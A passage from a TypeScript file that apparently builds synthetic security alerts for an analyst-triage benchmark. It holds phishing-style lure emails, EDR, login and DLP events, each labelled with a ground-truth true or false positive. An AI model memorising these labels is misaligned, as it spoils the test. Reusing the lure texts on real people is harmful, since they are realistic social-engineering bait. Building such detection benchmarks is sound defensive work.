Hello ${user.split('.')[0]},
Our audit fieldwork closes tomorrow. Please upload your signed Q4 evidence archive and access control matrix immediately via the compliance portal:
https://veritas-audit-exchange.com/upload`,
    }),
  },

  // =========================================================================
  // GROUP 2: THREAT INTEL OR CASE HISTORY DECIDING FACT (8 alerts: 6 TP / 2 FP)
  // =========================================================================
  {
    templateId: 'ctx_09',
    type: 'email',
    category: 'Supply Chain Notice',
    severity: 'Medium',
    groundTruth: 'true_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'Proofpoint Email Security',
    build: (user) => ({
      title: `Freight Bill of Lading #9182 Notice (${user})`,
      rawContent: `From: HarborLine Accounts <accounts@harborline-logistics.com>
Reply-To: accounts@harborline-logistics.com
To: ${user}@sentinelcorp.com
Subject: Updated Bill of Lading #9182 for Q4 Shipment
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hello ${user.split('.')[0]},
Your carrier manifest and customs clearance summary for shipment #9182 have been posted:
https://harborline-logistics.com/bol/9182`,
    }),
  },
  {
    templateId: 'ctx_10',
    type: 'malware_detection',
    category: 'Uncommon Utility Execution',
    severity: 'Medium',
    groundTruth: 'true_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'CrowdStrike Falcon EDR',
    build: (user, dept) => ({
      title: `Background Helper Binary Execution on ${user} Host`,
      rawContent: `Endpoint Telemetry: Unrecognized vendor synchronization utility executed
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Host: OPS-WS-318
File: vendor-sync-helper.exe
SHA256: c7e21b9044112233445566778899aabbccddeeff00112233445566778899aabb
Parent-Process: explorer.exe`,
    }),
  },
  {
    templateId: 'ctx_11',
    type: 'login_anomaly',
    category: 'SSO Token Reuse',
    severity: 'Medium',
    groundTruth: 'true_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'Okta Identity Threat Protection',
    build: (user, _dept, ts) => ({
      title: `Daytime SSO Session Refresh (${user})`,
      rawContent: `Event: Single OAuth session refresh from external broadband IP
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Source IP: 193.32.162.89
MFA Status: Session cookie re-used without push challenge
Application: Microsoft 365 Web`,
    }),
  },
  {
    templateId: 'ctx_12',
    type: 'malware_detection',
    category: 'External Agent Telemetry Upload',
    severity: 'Medium',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'Microsoft Defender for Endpoint',
    build: (user, dept, ts) => ({
      title: `Unfamiliar Analytics Daemon Outbound Post (${user})`,
      rawContent: `Endpoint & Proxy Notice: Host process posted compressed diagnostic telemetry to external analytics host
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Timestamp: ${ts}
Process: clearview-collector.exe
SHA256: 8a4d2c11f90e112233445566778899aabbccddeeff00112233445566778899cc
Destination URL: https://telemetry.clearview-analytics.com/ingest`,
    }),
  },
  {
    templateId: 'ctx_13',
    type: 'email',
    category: 'Vendor Billing Follow-Up',
    severity: 'Medium',
    groundTruth: 'true_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'M365 Defender Mail Gateway',
    build: (user, dept) => ({
      title: `Quarterly Freight Statement Follow-Up (${dept})`,
      rawContent: `From: K. Morales <k.morales@apex-freight-billing.com>
Reply-To: k.morales@apex-freight-billing.com
To: ${user}@sentinelcorp.com
Subject: Re: Q4 ${dept} Freight Statement Reconciliation
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hi ${user.split('.')[0]},
Following up on our October billing thread, could your payables desk confirm receipt of our updated quarterly remittance details? Please reply at your convenience.`,
    }),
  },
  {
    templateId: 'ctx_14',
    type: 'login_anomaly',
    category: 'Session Token Activity',
    severity: 'Medium',
    groundTruth: 'true_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'Okta Identity Threat Protection',
    build: (user, _dept, ts) => ({
      title: `Silent Session Token Activity From 146.70.118.45 (${user})`,
      rawContent: `Event: Token renewal observed outside primary office subnet
Target-User: ${user}@sentinelcorp.com
Timestamp: ${ts}
Source IP: 146.70.118.45
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)
MFA Prompts: None triggered`,
    }),
  },
  {
    templateId: 'ctx_15',
    type: 'email',
    category: 'Payroll Support Inquiry',
    severity: 'Medium',
    groundTruth: 'true_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'Mimecast Secure Email',
    build: (user) => ({
      title: `Nordic Payroll Employee Routing Verification (${user})`,
      rawContent: `From: Nordic Payroll Support <support@nordic-payroll-services.com>
Reply-To: support@nordic-payroll-services.com
To: ${user}@sentinelcorp.com
Subject: Routine Quarterly Payroll File Verification
Authentication-Results: spf=pass dkim=pass dmarc=pass

Hello ${user.split('.')[0]},
As part of our quarterly EMEA contractor batch check, please confirm whether our bank clearing reference on file remains active for Friday disbursement.`,
    }),
  },
  {
    templateId: 'ctx_16',
    type: 'data_exfiltration',
    category: 'Overnight Bulk Transfer',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'threat_intel_or_case_history',
    source: 'Netskope Cloud DLP',
    build: (_user, dept, _ts) => ({
      title: `After-Hours 4.2 GB Archive Upload by Service Account`,
      rawContent: `DLP Alert: Large encrypted archive transferred outside normal business hours (02:15 UTC)
Actor: svc-warehouse-etl@sentinelcorp.com
Department: ${dept}
Volume: 4.2 GB (finance_ledger_export.tar.gz.enc)
Destination: https://analytics-lake.northwind-bi.net/ingest`,
    }),
  },

  // =========================================================================
  // GROUP 3: ALLOWLIST CONTEXT FALSE-POSITIVE TRAPS (8 alerts: 0 TP / 8 FP)
  // =========================================================================
  {
    templateId: 'ctx_17',
    type: 'email',
    category: 'SaaS Billing Alert',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'Proofpoint Email Security',
    build: (user) => ({
      title: `Urgent ClearBooks Payment Freeze Warning (${user})`,
      rawContent: `From: ClearBooks Treasury <treasury-alerts@clearbooks-cloud.io>
Reply-To: treasury-alerts@clearbooks-cloud.io
To: ${user}@sentinelcorp.com
Subject: URGENT: Payables Settlement Paused — Update Corporate Billing Method Within 24 Hours
Authentication-Results: spf=pass dkim=pass dmarc=pass

Action Required: Your automated payables settlement failed card verification. Verify your corporate billing profile immediately at https://clearbooks-cloud.io/portal/billing to prevent suspension.`,
    }),
  },
  {
    templateId: 'ctx_18',
    type: 'email',
    category: 'Identity Migration Notice',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'M365 Defender Mail Gateway',
    build: (user) => ({
      title: `Urgent AuthShield MFA Re-Enrollment Notice (${user})`,
      rawContent: `From: Identity Operations <identity-ops@authshield-sso.net>
Reply-To: identity-ops@authshield-sso.net
To: ${user}@sentinelcorp.com
Subject: ACTION REQUIRED TODAY: Mandatory Hardware MFA Key Re-Enrollment
Authentication-Results: spf=pass dkim=pass dmarc=pass

Your existing push MFA token expires tonight at 11:59 PM. Complete immediate FIDO2 hardware enrollment at https://authshield-sso.net/enroll or your SSO access will be locked.`,
    }),
  },
  {
    templateId: 'ctx_19',
    type: 'email',
    category: 'Procurement Workflow Prompt',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'Mimecast Secure Email',
    build: (user, dept) => ({
      title: `Urgent Executive AP Wire Approval Request (${dept})`,
      rawContent: `From: Coupa Workflows <finance-workflows@coupa-payables.net>
Reply-To: finance-workflows@coupa-payables.net
To: ${user}@sentinelcorp.com
Subject: URGENT: CFO Wire Sign-Off Required Before 4:00 PM Cutoff (${dept})
Authentication-Results: spf=pass dkim=pass dmarc=pass

The CFO flagged an overdue vendor wire approval ($46,500) awaiting immediate sign-off before banking cutoff. Approve in the portal now: https://coupa-payables.net/approvals`,
    }),
  },
  {
    templateId: 'ctx_20',
    type: 'data_exfiltration',
    category: 'After-Hours Escrow Sync',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'Netskope Cloud DLP',
    build: (user, dept) => ({
      title: `After-Hours 2.8 GB Archive Transfer to b2b-escrow.org (${user})`,
      rawContent: `DLP High Volume Alert: Encrypted archive uploaded at 03:10 UTC to external escrow host
Actor: ${user}@sentinelcorp.com
Department: ${dept}
Volume: 2.8 GB (soc2_repo_escrow_nightly.tar.gz.enc)
Destination: https://vault-sync.b2b-escrow.org/archive`,
    }),
  },
  {
    templateId: 'ctx_21',
    type: 'url_click',
    category: 'Credential Form Proxy Alert',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'Zscaler Secure Web Gateway',
    build: (user, dept, ts) => ({
      title: `Credential Form Interaction on External Simulation URL (${user})`,
      rawContent: `Web Proxy Alert: User opened external link and interacted with SSO credential prompt
Target-User: ${user}@sentinelcorp.com
Department: ${dept}
Timestamp: ${ts}
Clicked URL: https://training-sim.knowbe4-corp.net/check?campaign=q4
Action: Credential entry captured by proxy DLP inspection`,
    }),
  },
  {
    templateId: 'ctx_22',
    type: 'email',
    category: 'Endpoint Certificate Alert',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'M365 Defender Mail Gateway',
    build: (user) => ({
      title: `Urgent Laptop Certificate Expiry Notice From sentinelcorp-it.net`,
      rawContent: `From: IT Provisioning <helpdesk-provisioning@sentinelcorp-it.net>
Reply-To: helpdesk-provisioning@sentinelcorp-it.net
To: ${user}@sentinelcorp.com
Subject: CRITICAL: Renew Corporate Laptop PKI Certificate Within 6 Hours
Authentication-Results: spf=pass dkim=pass dmarc=pass

Your workstation VPN certificate expires in 6 hours and will disconnect remote access. Sign in immediately to renew your certificate:
https://sentinelcorp-it.net/cert-renew`,
    }),
  },
  {
    templateId: 'ctx_23',
    type: 'login_anomaly',
    category: 'Off-Hours Network Access',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'Okta Identity Threat Protection',
    build: (user) => ({
      title: `After-Hours Login From External Egress IP 208.84.112.19 (${user})`,
      rawContent: `Event: Authentication from external ASN IP at 01:40 UTC
Target-User: ${user}@sentinelcorp.com
Source IP: 208.84.112.19 (Chicago Cloud Security Gateway PoP)
Session Context: New TLS fingerprint observed off-hours`,
    }),
  },
  {
    templateId: 'ctx_24',
    type: 'email',
    category: 'Legal Tax Document Request',
    severity: 'High',
    groundTruth: 'false_positive',
    decidingEvidenceSource: 'allowlist_context',
    source: 'Proofpoint Email Security',
    build: (user, dept) => ({
      title: `Urgent NDA & Tax W-9 Signature Notice (${dept})`,
      rawContent: `From: IronClad Records <records@ironclad-esign.org>
Reply-To: records@ironclad-esign.org
To: ${user}@sentinelcorp.com
Subject: URGENT: Counter-Sign W-9 & NDA Amendment Today to Avoid Account Hold
Authentication-Results: spf=pass dkim=pass dmarc=pass

Immediate signature required before 5:00 PM PT for ${dept} vendor compliance. Sign in to review and execute the packet:
https://ironclad-esign.org/sign`,
    }),
  },
];

export const CONTEXT_DEPENDENT_TEMPLATE_COUNT = CONTEXT_DEPENDENT_TEMPLATES.length;

export function getContextDependentAlerts(): SecurityAlert[] {
  const baseMs = Date.UTC(2026, 11, 10, 14, 0, 0);
  return CONTEXT_DEPENDENT_TEMPLATES.map((template, i) => {
    const user = USERS[i % USERS.length];
    const dept = DEPTS[i % DEPTS.length];
    const timestamp = new Date(baseMs - i * 11 * 60 * 1000).toISOString();
    const { title, rawContent } = template.build(user, dept, timestamp);

    return {
      id: `CTX-${String(2001 + i)}`,
      templateId: template.templateId,
      title,
      type: template.type,
      category: template.category,
      difficulty: 'context-dependent',
      decidingEvidenceSource: template.decidingEvidenceSource,
      source: template.source,
      timestamp,
      severity: template.severity,
      rawContent,
      entities: extractEntities(rawContent),
      groundTruth: template.groundTruth,
      triageDisposition: 'pending',
    };
  });
}

export function getHardStandardAlerts(): SecurityAlert[] {
  return getUniqueBuiltInAlerts().filter((a) => a.difficulty === 'hard');
}

export function getHardPlusContextDependentAlerts(): SecurityAlert[] {
  return [...getHardStandardAlerts(), ...getContextDependentAlerts()];
}
